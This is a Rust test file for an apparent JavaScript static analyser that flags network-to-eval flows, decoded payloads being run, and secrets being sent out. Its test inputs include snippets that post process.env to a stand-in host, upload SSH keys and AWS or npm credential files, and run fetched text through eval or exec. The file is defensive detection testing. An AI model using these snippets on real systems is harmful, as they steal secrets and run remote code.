        assert_eq!(hits.len(), 1, "{:?}", a.flows);
        let at = hits[0].sink;
        assert_eq!(&src[at.start as usize..at.end as usize], "vuln.scan()");
        let facts: Vec<_> = a.file.facts.iter().filter(|f| f.kind() == FactKind::Flow).collect();
        assert_eq!(facts.len(), 1);
        assert_eq!(facts[0].flow_sink, Some(FlowSink::Callee));
        assert!(facts[0].validate().is_empty());
    }

    #[test]
    fn reading_a_response_the_normal_way_is_no_flow() {
        let f = run(
            "a.js",
            "async function f() { const r = await fetch(u); const t = await r.text(); const j = await r.json(); t.trim(); }",
        );
        assert!(f.facts.iter().all(|x| x.kind() != FactKind::Flow), "{:?}", f.facts);
    }

    #[test]
    fn an_aliased_fetch_still_counts_as_a_source() {
        let f = flows("a.js", "const g = fetch; g(u).then(t => eval(t));");
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].0, "eval(t)");
    }

    #[test]
    fn http_response_data_reaching_new_function_is_a_flow() {
        let f = flows(
            "a.js",
            r#"const https = require("https");
               https.get(u, res => { res.on("data", d => { new Function(d)(); }); });"#,
        );
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].0.starts_with("new Function(d)"));
        assert!(f[0].1.starts_with("https.get("));
    }

    #[test]
    fn a_named_import_source_counts() {
        let f = flows("a.js", r#"import { get } from "https"; get(u, r => r.on("d", x => eval(x)));"#);
        assert_eq!(f.len(), 1, "{f:?}");
    }

    #[test]
    fn network_data_reaching_a_command_is_a_flow() {
        let f = flows(
            "a.js",
            r#"const cp = require("child_process");
               async function f() { const t = await (await fetch(u)).text(); cp.exec(t); }"#,
        );
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].0, "cp.exec(t)");
    }

    #[test]
    fn websocket_messages_reaching_vm_are_a_flow() {
        let f = flows(
            "a.js",
            r#"const vm = require("vm");
               const ws = new WebSocket(u);
               ws.onmessage = e => { vm.runInThisContext(e.data); };"#,
        );
        assert_eq!(f.len(), 1, "{f:?}");
    }

    #[test]
    fn local_data_reaching_a_sink_is_not_a_flow() {
        let f = flows("a.js", r#"const vm = require("vm"); vm.runInThisContext("1");"#);
        assert!(f.is_empty());
        let f = flows("a.js", "const c = 'x'; eval(c); fetch(u);");
        assert!(f.is_empty());
    }

    #[test]
    fn file_data_is_not_network_data() {
        let f = flows("a.js", r#"const fs = require("fs"); fs.readFile(p, (e, d) => eval(d));"#);
        assert!(f.is_empty(), "{f:?}");
    }

    #[test]
    fn a_flow_does_not_replace_the_unresolved_code_fact() {
        let a = analyze_file_full(
            &RelPath::new("a.js").unwrap(),
            "async function f() { const t = await (await fetch(u)).text(); eval(t); }",
            &Catalog::node_defaults(),
        )
        .unwrap();
        assert_eq!(a.flows.len(), 1);
        assert!(reasons(&a.file).contains(&UnresolvedReason::Eval));
    }

    #[test]
    fn a_file_with_syntax_errors_has_no_flows() {
        let a = analyze_file_full(
            &RelPath::new("a.js").unwrap(),
            "fetch(u).then(t => eval(t)",
            &Catalog::node_defaults(),
        )
        .unwrap();
        assert!(a.flows.is_empty());
    }

    #[test]
    fn a_flow_is_a_valid_fact_at_the_sink_with_its_origin() {
        let src = "async function f() { const t = await (await fetch(u)).text(); eval(t); }";
        let f = run("a.js", src);
        let flow: Vec<_> = f.facts.iter().filter(|x| x.kind() == FactKind::Flow).collect();
        assert_eq!(flow.len(), 1);
        let fact = flow[0];
        assert!(fact.validate().is_empty());
        assert_eq!(fact.detail().map(|d| d.text()), Some("fetch(u)"));
        let at = fact.at();
        assert_eq!(&src[at.start_byte as usize..at.end_byte as usize], "eval(t)");
        let o = fact.origin.as_ref().unwrap();
        assert_eq!(&src[o.start_byte as usize..o.end_byte as usize], "fetch(u)");
    }

    #[test]
    fn flow_facts_have_distinct_ids_and_sit_beside_the_other_facts() {
        let f = run(
            "a.js",
            "async function f() { const t = await (await fetch(u)).text(); eval(t); eval(t); }",
        );
        assert_eq!(count(&f, FactKind::Flow), 2);
        assert_eq!(count(&f, FactKind::Effect), 3); // fetch + two evals
        let mut ids: Vec<_> = f.facts.iter().map(|x| x.id().clone()).collect();
        ids.sort();
        ids.dedup();
        assert_eq!(ids.len(), f.facts.len());
        assert!(f.facts.iter().all(|x| x.validate().is_empty()));
    }

    #[test]
    fn no_flow_means_no_flow_facts() {
        let f = run("a.js", "const c = 'x'; eval(c); fetch('https://example.com');");
        assert_eq!(count(&f, FactKind::Flow), 0);
    }

    // ---- timers ----

    fn timer(f: &FileImports) -> Option<Timing> {
        f.facts.iter().find(|x| x.kind() == FactKind::Timer).and_then(|x| x.timing)
    }

    fn timing(lane: Lane, delay_ms: Delay, cleared: Option<bool>) -> Option<Timing> {
        Some(Timing { lane, delay_ms, cleared })
    }

    #[test]
    fn set_timeout_is_a_deferred_timer_with_a_known_delay() {
        let f = run("a.js", "setTimeout(() => {}, 1000);");
        assert_eq!(timer(&f), timing(Lane::Deferred, Delay::Known(1000), Some(false)));
        assert_eq!(count(&f, FactKind::Call), 1);
        assert!(effect(&f).is_none());
        assert!(reasons(&f).is_empty());
        assert!(f.facts.iter().all(|x| x.validate().is_empty()));
    }

    #[test]
    fn set_interval_is_recurring_and_a_cleared_handle_is_noted() {
        let f = run("a.js", "const h = setInterval(f, 5000); clearInterval(h);");
        assert_eq!(timer(&f), timing(Lane::Recurring, Delay::Known(5000), Some(true)));
    }

    #[test]
    fn set_immediate_is_the_immediate_lane() {
        let f = run("a.js", "setImmediate(f);");
        assert_eq!(timer(&f), timing(Lane::Immediate, Delay::Known(0), Some(false)));
    }

    #[test]
    fn delays_follow_what_node_does() {
        assert_eq!(timer(&run("a.js", "setTimeout(f);")).unwrap().delay_ms, Delay::Known(1));
        assert_eq!(timer(&run("a.js", "setTimeout(f, 0);")).unwrap().delay_ms, Delay::Known(1));
        assert_eq!(timer(&run("a.js", "setTimeout(f, 5.7);")).unwrap().delay_ms, Delay::Known(5));
        assert_eq!(
            timer(&run("a.js", "setTimeout(f, 3000000000);")).unwrap().delay_ms,
            Delay::Known(1)
        );
    }

    #[test]
    fn a_computed_delay_is_unresolved_and_reported() {
        let f = run("a.js", "setTimeout(f, n);");
        assert_eq!(timer(&f).unwrap().delay_ms, Delay::Unresolved);
        assert_eq!(reasons(&f), vec![UnresolvedReason::RuntimeDelay]);
    }

    #[test]
    fn an_escaping_handle_is_unknown_and_an_unused_one_is_not_cleared() {
        let f = run("a.js", "const h = setTimeout(f, 1); register(h);");
        assert_eq!(timer(&f).unwrap().cleared, None);
        let f = run("a.js", "const h = setTimeout(f, 1);");
        assert_eq!(timer(&f).unwrap().cleared, Some(false));
        let f = run("a.js", "function g() { return setInterval(f, 1); }");
        assert_eq!(timer(&f).unwrap().cleared, None);
    }

    #[test]
    fn a_string_callback_is_a_code_load() {
        let f = run("a.js", r#"setTimeout("go()", 10);"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, Some("go()".into()))));
        assert_eq!(timer(&f).unwrap().lane, Lane::Deferred);
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn a_built_string_callback_is_a_code_load_reported_as_computed() {
        let f = run("a.js", "setTimeout(`go(${x})`, 10);");
        assert_eq!(effect(&f), Some((Effect::CodeLoad, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::Eval]);
        let f = run("a.js", r#"setTimeout("a" + b, 10);"#);
        assert_eq!(effect(&f), Some((Effect::CodeLoad, None)));
    }

    #[test]
    fn a_callback_we_cannot_see_is_reported() {
        let f = run("a.js", "setTimeout(getCb(), 10);");
        assert_eq!(reasons(&f), vec![UnresolvedReason::EventHandler]);
        assert!(effect(&f).is_none());
    }

    #[test]
    fn timers_are_found_through_every_route() {
        assert!(timer(&run("a.js", "globalThis.setTimeout(f, 5);")).is_some());
        assert!(timer(&run("a.js", "const t = setTimeout; t(f, 5);")).is_some());
        assert!(timer(&run("a.js", r#"require("timers").setTimeout(f, 5);"#)).is_some());
        assert!(timer(&run("a.js", r#"import { setInterval as si } from "timers"; si(f, 5);"#))
            .is_some());
        assert!(timer(&run("a.js", r#"const { setImmediate: si } = require("timers"); si(f);"#))
            .is_some());
    }

    #[test]
    fn a_local_set_timeout_is_not_trusted() {
        let f = run("a.js", "function g(setTimeout) { setTimeout(f, 1); }");
        assert!(timer(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::AmbiguousBinding]);
    }

    #[test]
    fn a_timer_used_as_a_value_is_reported() {
        let f = run("a.js", "run(setTimeout);");
        assert_eq!(reasons(&f), vec![UnresolvedReason::IndirectUse]);
    }

    #[test]
    fn network_text_run_by_a_timer_is_a_flow() {
        let f = flows("a.js", "fetch(u).then(t => setTimeout(t, 0));");
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].0.starts_with("setTimeout(t"));
    }

    #[test]
    fn a_function_callback_or_a_tainted_delay_is_not_a_flow() {
        let f = flows("a.js", "fetch(u).then(t => setTimeout(() => go(), t));");
        assert!(f.is_empty(), "{f:?}");
        let f = flows("a.js", "fetch(u); setTimeout(go, 10);");
        assert!(f.is_empty(), "{f:?}");
    }

    // ---- more catalog coverage ----

    #[test]
    fn fs_promises_calls_match_the_catalog() {
        let f = run("a.js", r#"import { readFile } from "fs/promises"; readFile("/etc/passwd");"#);
        assert_eq!(effect(&f), Some((Effect::FsRead, Some("/etc/passwd".into()))));
        let f = run(
            "a.js",
            r#"const fsp = require("fs/promises"); async function f() { await fsp.unlink("x"); }"#,
        );
        assert_eq!(effect(&f), Some((Effect::FsDelete, Some("x".into()))));
        assert!(reasons(&f).is_empty());
    }

    #[test]
    fn the_node_prefix_reaches_the_same_entries() {
        let f = run("a.js", r#"import { writeFile } from "node:fs/promises"; writeFile("a", "b");"#);
        assert_eq!(effect(&f), Some((Effect::FsWrite, Some("a".into()))));
    }

    #[test]
    fn an_fs_promises_member_we_do_not_catalogue_is_reported() {
        let f = run("a.js", r#"import { open } from "fs/promises"; open("x");"#);
        assert!(effect(&f).is_none());
        assert_eq!(reasons(&f), vec![UnresolvedReason::UncatalogedMember]);
    }

    #[test]
    fn a_worker_runs_code_from_a_path() {
        let f = run("a.js", r#"const { Worker } = require("worker_threads"); new Worker("./w.js");"#);
        assert_eq!(effect(&f), Some((Effect::DynamicLoad, Some("./w.js".into()))));
        let f = run("a.js", r#"const { Worker } = require("worker_threads"); new Worker(p);"#);
        assert_eq!(effect(&f), Some((Effect::DynamicLoad, None)));
        assert_eq!(reasons(&f), vec![UnresolvedReason::ComputedAccess]);
    }

    #[test]
    fn network_data_reaching_a_worker_is_a_flow() {
        let f = flows(
            "a.js",
            r#"const { Worker } = require("worker_threads");
               async function f() { const t = await (await fetch(u)).text(); new Worker(t); }"#,
        );
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].0.starts_with("new Worker(t)"));
    }

    #[test]
    fn http2_and_tls_connections_are_network_effects() {
        let f = run("a.js", r#"const h2 = require("http2"); h2.connect("https://example.com");"#);
        assert_eq!(effect(&f), Some((Effect::NetOut, Some("https://example.com".into()))));
        let f = run("a.js", r#"const tls = require("tls"); tls.connect(443, "example.com");"#);
        assert_eq!(effect(&f).map(|e| e.0), Some(Effect::NetOut));
    }

    // ---- decoded text that is run ----

    fn decoded(src: &str) -> usize {
        let f = run("a.js", src);
        f.facts.iter().filter(|x| x.flow_sink == Some(FlowSink::Decoded)).count()
    }

    #[test]
    fn decoded_text_that_is_run_is_a_flow() {
        for src in [
            "eval(atob(p));",
            "eval(window.atob(p));",
            "new Function(Buffer.from(p, 'base64').toString())();",
            "const s = Buffer.from(p, 'hex').toString('utf8'); eval(s);",
            "const { Buffer } = require('buffer'); eval(Buffer.from(p, 'base64') + '');",
            "const cp = require('child_process'); cp.execSync(String.fromCharCode(108, 115));",
            "const vm = require('vm'); const d = s => atob(s); vm.runInThisContext(d(p));",
        ] {
            assert_eq!(decoded(src), 1, "{src}");
        }
    }

    #[test]
    fn decoding_without_running_or_running_without_decoding_is_no_decoded_flow() {
        for src in [
            "const s = atob(p); show(s);",
            "eval(Buffer.from(p).toString('base64'));",
            "eval(Buffer.from(p, 'utf8').toString());",
            "function atob(x) { return x; } eval(atob(p));",
            "eval(code); atob(p);",
        ] {
            assert_eq!(decoded(src), 0, "{src}");
        }
    }

    // ---- the environment and credential files sent away ----

    fn sent(src: &str) -> usize {
        let f = run("a.js", src);
        f.facts.iter().filter(|x| x.flow_sink == Some(FlowSink::Sent)).count()
    }

    #[test]
    fn the_whole_environment_sent_over_the_network_is_found() {
        for src in [
            "fetch(u, { method: 'POST', body: JSON.stringify(process.env) });",
            "const d = process.env; fetch('https://x.invalid/?d=' + btoa(JSON.stringify(d)));",
            "const d = { ...process.env }; fetch(u, { body: d });",
            "const { env } = process; fetch(u, { body: JSON.stringify(env) });",
            "const https = require('https'); https.request(o).end(JSON.stringify(process.env));",
            "const https = require('https'); const r = https.request(o); r.write(JSON.stringify(process.env));",
            "const net = require('net'); const s = net.connect(1, 'h'); s.write(Object.entries(process.env).join());",
            "const s = new WebSocket(u); s.onopen = () => s.send(JSON.stringify(process.env));",
            "const axios = require('axios'); axios.post(u, process.env);",
            "function out(d) { fetch(u, { body: d }); } out(JSON.stringify(process.env));",
            "const payload = {}; payload.env = process.env; fetch(u, payload);",
        ] {
            assert_eq!(sent(src), 1, "{src}");
        }
    }

    #[test]
    fn a_credential_file_sent_over_the_network_is_found() {
        for src in [
            "const fs = require('fs'); fetch(u, { body: fs.readFileSync('/home/a/.ssh/id_rsa') });",
            "const fs = require('fs'), path = require('path'), os = require('os'); const k = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8'); fetch(u, { body: k });",
            "const fs = require('fs'); fs.readFile(`${home}/.aws/credentials`, (e, d) => fetch(u, { body: d }));",
            "import { readFile } from 'fs/promises'; const k = await readFile(home + '/.git-credentials'); fetch(u, { body: k.toString() });",
        ] {
            assert_eq!(sent(src), 1, "{src}");
        }
    }

    #[test]
    fn ordinary_use_of_the_environment_and_files_is_not_a_send() {
        for src in [
            "fetch(u, { headers: { authorization: process.env.API_TOKEN } });",
            "const e = process.env; fetch(e.API_URL);",
            "fetch(urlFrom(process.env));",
            "const config = load(process.env); fetch(config.url, { body: config.body });",
            "const cp = require('child_process'); cp.spawn('x', [], { env: process.env }); fetch(u);",
            "const fs = require('fs'); fetch(u, { body: fs.readFileSync('package.json') });",
            "const fs = require('fs'); const k = fs.readFileSync(home + '/.npmrc'); parse(k); fetch(u);",
            "const { PATH } = process.env; fetch(u, { body: PATH });",
            "out.write(JSON.stringify(process.env)); fetch(u);",
        ] {
            assert_eq!(sent(src), 0, "{src}");
        }
    }

    #[test]
    fn very_long_chains_do_not_make_the_send_check_slow() {
        // No network source here: the network flow check has its own, older, cost on such chains.
        let start = std::time::Instant::now();
        for link in [".then(f)", ".end()", ".map(f)"] {
            let src = format!(
                "const d = process.env; d{};",
                link.repeat(20_000)
            );
            run("a.js", &src);
        }
        assert!(start.elapsed().as_secs() < 60, "{:?}", start.elapsed());
    }

    // ---- environment reads ----

    fn env(src: &str) -> Vec<Option<String>> {
        let f = run("a.ts", src);
        f.facts
            .iter()
            .filter(|x| x.effect == Some(Effect::EnvRead))
            .map(|x| x.detail().map(|d| d.text().to_string()))
            .collect()
    }

    #[test]
    fn a_read_of_one_variable_carries_its_name() {
        for src in [
            "process.env.TOKEN;",
            "process.env['TOKEN'];",
            "globalThis.process.env.TOKEN;",
            "const p = process; p.env.TOKEN;",
            "import p from 'node:process'; p.env.TOKEN;",
            "require('process').env.TOKEN;",
            "import { env } from 'process'; env.TOKEN;",
            "const { TOKEN } = process.env;",
            "(process.env as any).TOKEN;",
            "process.env.TOKEN ||= 'x';",
        ] {
            assert_eq!(env(src), vec![Some("TOKEN".to_string())], "{src}");
        }
        assert_eq!(env("process.env[k];"), vec![Some("[k]".to_string())]);
    }

    #[test]
    fn a_read_of_the_whole_environment_carries_no_name() {
        for src in [
            "JSON.stringify(process.env);",
            "const e = process.env; e.TOKEN;",
            "const x = { ...process.env };",
            "const { env } = process; env.TOKEN;",
            "import { env } from 'process'; send(env);",
        ] {
            assert_eq!(env(src), vec![None], "{src}");
        }
    }

    #[test]
    fn writing_a_variable_is_not_a_read_and_a_local_process_is_not_the_process() {
        for src in [
            "process.env.A = '1';",
            "process.env['A'] = '1';",
            "delete process.env.A;",
            "process.env = {};",
            "function f(process) { return process.env.A; }",
            "const process = { env: {} }; process.env.A;",
            "config.env.A;",
        ] {
            assert!(env(src).is_empty(), "{src}: {:?}", env(src));
        }
    }

    // ---- function summaries ----

    fn summaries(name: &str, src: &str) -> Vec<forge_analysis_schema::FunctionSummary> {
        analyze_file_full(&RelPath::new(name).unwrap(), src, &Catalog::node_defaults())
            .unwrap()
            .summaries
    }

    fn named<'a>(
        v: &'a [forge_analysis_schema::FunctionSummary],
        n: &str,
    ) -> &'a forge_analysis_schema::FunctionSummary {
        v.iter().find(|s| s.name.as_ref().is_some_and(|q| q.text() == n)).unwrap()
    }

    #[test]
    fn every_file_has_a_top_level_summary() {
        let s = summaries("a.js", "1;");
        assert_eq!(s.len(), 1);
        assert!(s[0].reachable_from_entry);
        assert_eq!(s[0].lanes, vec![Lane::Immediate]);
    }

    #[test]
    fn a_file_that_does_not_parse_has_no_summaries() {
        assert!(summaries("a.js", "function (").is_empty());
    }

    #[test]
    fn a_delete_inside_a_helper_reaches_the_top_level_through_the_call() {
        let s = summaries(
            "a.js",
            r#"import fs from "fs"; function wipe(p){ fs.unlinkSync(p); } wipe("x");"#,
        );
        assert_eq!(named(&s, "wipe").direct_effects.len(), 1);
        assert_eq!(named(&s, "wipe").direct_effects[0].effect, Effect::FsDelete);
        assert!(s[0].direct_effects.is_empty());
        assert!(s[0].transitive_effects.contains(&Effect::FsDelete));
    }

    #[test]
    fn an_effect_in_a_timer_callback_is_deferred() {
        let s = summaries(
            "a.js",
            r#"import fs from "fs"; setTimeout(() => { fs.unlinkSync("x"); }, 5000);"#,
        );
        assert_eq!(s[1].lanes, vec![Lane::Deferred]);
        assert_eq!(s[1].direct_effects[0].effect, Effect::FsDelete);
    }

    #[test]
    fn an_interval_callback_is_recurring() {
        let s = summaries("a.js", "setInterval(function tick(){ }, 1000);");
        assert_eq!(named(&s, "tick").lanes, vec![Lane::Recurring]);
    }

    #[test]
    fn an_unused_function_is_listed_but_not_reachable() {
        let s = summaries("a.js", r#"import fs from "fs"; function later(){ fs.unlinkSync("x"); }"#);
        let f = named(&s, "later");
        assert!(!f.reachable_from_entry);
        assert!(f.transitive_effects.contains(&Effect::FsDelete));
    }

    #[test]
    fn facts_carry_the_function_they_are_inside() {
        let a = analyze_file_full(
            &RelPath::new("a.js").unwrap(),
            r#"import fs from "fs"; function wipe(p){ fs.unlinkSync(p); }"#,
            &Catalog::node_defaults(),
        )
        .unwrap();
        let wipe = named(&a.summaries, "wipe").id;
        let inside = a.file.facts.iter().filter(|f| f.within == Some(wipe)).count();
        assert!(inside >= 2, "call and effect facts sit inside wipe");
        assert!(a.file.facts.iter().all(|f| f.within.is_some()));
    }

    #[test]
    fn summaries_do_not_add_or_remove_facts() {
        // Same source, with and without an extra unreachable function: only that function's
        // own facts differ.
        let base = run("a.js", r#"const fs = require("fs"); fs.unlinkSync("x");"#);
        let more = run("a.js", r#"const fs = require("fs"); fs.unlinkSync("x"); function z(){}"#);
        assert_eq!(base.facts.len(), more.facts.len());
    }

    // ---- linking across files ----

    fn project(
        files: &[(&str, &str)],
        entries: &[usize],
    ) -> forge_analysis_schema::Linked {
        use crate::imports::link::{link, LinkFile};
        let cat = Catalog::node_defaults();
        let rels: Vec<RelPath> = files.iter().map(|(p, _)| RelPath::new(p).unwrap()).collect();
        let analyses: Vec<Analysis> = files
            .iter()
            .zip(&rels)
            .map(|((_, src), rel)| analyze_file_full(rel, src, &cat).unwrap())
            .collect();
        let lf: Vec<LinkFile<'_>> = rels
            .iter()
            .zip(&analyses)
            .map(|(path, a)| LinkFile { path, info: &a.link })
            .collect();
        let all: std::collections::BTreeSet<String> =
            files.iter().map(|(p, _)| p.to_string()).collect();
        link(&lf, &all, entries)
    }

    fn top_effects(l: &forge_analysis_schema::Linked, file: u32) -> Vec<Effect> {
        l.fns
            .iter()
            .find(|f| f.at.file == file && f.at.func == forge_analysis_schema::FnId(0))
            .unwrap()
            .transitive_effects
            .clone()
    }

    fn prop_follows(l: &forge_analysis_schema::Linked) -> Vec<(u32, u32, u32, u32)> {
        l.followed_calls
            .iter()
            .filter(|c| c.via_prop)
            .map(|c| (c.from.file, c.from.func.0, c.to.file, c.to.func.0))
            .collect()
    }

    #[test]
    fn a_function_handed_to_a_prop_is_followed_to_the_call_of_that_prop() {
        let l = project(
            &[(
                "a.jsx",
                r#"import fs from "fs";
function Screen({ onDone }) { onDone(); return null; }
export function App() { return <Screen onDone={() => fs.unlinkSync("x")} />; }
App();"#,
            )],
            &[],
        );
        assert_eq!(prop_follows(&l).len(), 1, "{:?}", l.followed_calls);
        let screen = l.fns.iter().find(|f| f.at.func.0 == 1).unwrap();
        assert!(screen.transitive_effects.contains(&Effect::FsDelete), "{:?}", screen.transitive_effects);
    }

    #[test]
    fn a_prop_called_as_props_dot_name_is_followed() {
        let l = project(
            &[(
                "a.jsx",
                r#"function Screen(props) { props.onBack(); return null; }
function App() { return <Screen onBack={() => 1} />; }
App();"#,
            )],
            &[],
        );
        assert_eq!(prop_follows(&l).len(), 1, "{:?}", l.followed_calls);
    }

    #[test]
    fn a_prop_follows_across_files_through_the_import() {
        let l = project(
            &[
                (
                    "a.jsx",
                    r#"import { Screen } from "./s.jsx";
import fs from "fs";
export function App() { return <Screen onDone={() => fs.unlinkSync("x")} />; }
App();"#,
                ),
                ("s.jsx", r#"export function Screen({ onDone }) { onDone(); return null; }"#),
            ],
            &[0],
        );
        let f = prop_follows(&l);
        assert_eq!(f.len(), 1, "{:?}", l.followed_calls);
        assert_eq!((f[0].0, f[0].2), (1, 0), "from s.jsx into a.jsx");
        let screen = l.fns.iter().find(|x| x.at.file == 1 && x.at.func.0 == 1).unwrap();
        assert!(screen.transitive_effects.contains(&Effect::FsDelete));
        assert!(screen.reachable_from_entry);
    }

    #[test]
    fn a_prop_with_one_use_we_cannot_name_is_not_called_followed_but_still_reaches() {
        let l = project(
            &[(
                "a.jsx",
                r#"import fs from "fs";
function Screen({ onDone }) { onDone(); return null; }
function App(p) { return <><Screen onDone={() => fs.unlinkSync("x")} /><Screen onDone={p.other} /></>; }
App();"#,
            )],
            &[],
        );
        assert!(prop_follows(&l).is_empty(), "{:?}", l.followed_calls);
        let screen = l.fns.iter().find(|f| f.at.func.0 == 1).unwrap();
        assert!(screen.transitive_effects.contains(&Effect::FsDelete));
    }

    #[test]
    fn a_spread_into_the_component_stops_the_claim() {
        let l = project(
            &[(
                "a.jsx",
                r#"function Screen({ onDone }) { onDone(); return null; }
function App(p) { return <Screen onDone={() => 1} {...p} />; }
App();"#,
            )],
            &[],
        );
        assert!(prop_follows(&l).is_empty(), "{:?}", l.followed_calls);
    }

    #[test]
    fn a_prop_nobody_hands_a_function_to_is_not_followed() {
        let l = project(
            &[("a.jsx", r#"function Screen({ onDone }) { onDone(); return null; } Screen({});"#)],
            &[],
        );
        assert!(prop_follows(&l).is_empty());
    }

    #[test]
    fn a_delete_in_an_imported_helper_reaches_the_importer() {
        let l = project(
            &[
                ("a.js", r#"import { wipe } from "./b.js"; wipe("x");"#),
                ("b.js", r#"import fs from "fs"; export function wipe(p){ fs.unlinkSync(p); }"#),
            ],
            &[],
        );
        assert_eq!(top_effects(&l, 0), vec![Effect::FsDelete]);
        assert!(l.unlinked.is_empty(), "{:?}", l.unlinked);
    }

    #[test]
    fn commonjs_files_link_the_same_way() {
        let l = project(
            &[
                ("a.js", r#"const { wipe } = require("./b"); wipe("x");"#),
                ("b.js", r#"const fs = require("fs"); exports.wipe = function(p){ fs.unlinkSync(p); };"#),
            ],
            &[],
        );
        assert_eq!(top_effects(&l, 0), vec![Effect::FsDelete]);
        assert!(l.unlinked.is_empty(), "{:?}", l.unlinked);
    }

    #[test]
    fn a_file_loaded_from_a_timer_runs_deferred() {
        let l = project(
            &[
                ("a.js", r#"setTimeout(() => { require("./b"); }, 5000);"#),
                ("b.js", r#"require("fs").unlinkSync("x");"#),
            ],
            &[],
        );
        let b = l.fns.iter().find(|f| f.at.file == 1).unwrap();
        assert_eq!(b.lanes, vec![Lane::Deferred]);
        assert_eq!(top_effects(&l, 0), vec![Effect::FsDelete]);
    }

    #[test]
    fn packages_are_listed_as_unlinked_and_node_modules_are_not() {
        let l = project(&[("a.js", r#"import fs from "fs"; import _ from "lodash";"#)], &[]);
        assert_eq!(l.unlinked.len(), 1);
        assert_eq!(l.unlinked[0].reason, forge_analysis_schema::UnlinkedReason::ExternalPackage);
        assert_eq!(l.unlinked[0].spec.text(), "lodash");
    }

    #[test]
    fn a_file_that_does_not_parse_can_still_be_linked_to() {
        let l = project(&[("a.js", r#"import "./b.js";"#), ("b.js", "function (")], &[]);
        assert_eq!(l.fns.len(), 2);
        assert!(l.fns.iter().all(|f| f.reachable_from_entry));
    }

    #[test]
    fn linking_does_not_change_per_file_facts() {
        let a = analyze_file_full(
            &RelPath::new("a.js").unwrap(),
            r#"import { f } from "./b.js"; f();"#,
            &Catalog::node_defaults(),
        )
        .unwrap();
        let b = analyze_file_full(
            &RelPath::new("a.js").unwrap(),
            r#"import { f } from "./b.js"; f();"#,
            &Catalog::node_defaults(),
        )
        .unwrap();
        assert_eq!(a.file.facts.len(), b.file.facts.len());
        assert_eq!(a.link, b.link, "same input, same link info");
    }

    #[test]
    fn destructuring_fs_promises_is_read_as_fs_promises() {
        for src in [
            r#"const { writeFile, mkdir } = require("fs").promises; writeFile("x", "y");"#,
            r#"const fsp = require("node:fs").promises; fsp.writeFile("x", "y");"#,
        ] {
            let f = run("a.js", src);
            assert_eq!(effect(&f).map(|e| e.0), Some(Effect::FsWrite), "{src}");
            assert!(reasons(&f).is_empty(), "{src}: {:?}", reasons(&f));
        }
    }

    #[test]
    fn destructuring_another_member_is_tracked_but_not_named() {
        let f = run("a.js", r#"const { a } = require("fs").constants; a();"#);
        assert!(!reasons(&f).contains(&UnresolvedReason::UnsupportedSyntax), "{:?}", reasons(&f));
        assert!(!reasons(&f).is_empty(), "the call is still reported");
        // What still cannot be followed is still said.
        let f = run("a.js", r#"const { a, ...rest } = require("fs").constants;"#);
        assert_eq!(reasons(&f), vec![UnresolvedReason::UnsupportedSyntax]);
    }

    #[test]
    fn a_script_without_an_extension_is_read_when_its_first_line_names_a_runtime() {
        for first in ["#!/usr/bin/env node", "#!/usr/bin/node\r", "#!/usr/bin/env -S node --no-warnings", "#!/usr/bin/env bun"] {
            let f = run("bin/cli", &format!("{first}\nrequire(\"fs\").rmSync(\"x\");\n"));
            assert_eq!(effect(&f).map(|e| e.0), Some(Effect::FsDelete), "{first}");
        }
        let catalog = Catalog::node_defaults();
        for (path, src) in [("bin/cli", "#!/bin/sh\necho\n"), ("bin/cli", "require(1)"), ("notes.txt", "#!/usr/bin/env node\n")] {
            assert!(analyze_file(&RelPath::new(path).unwrap(), src, &catalog).is_none(), "{path} {src}");
        }
    }
}
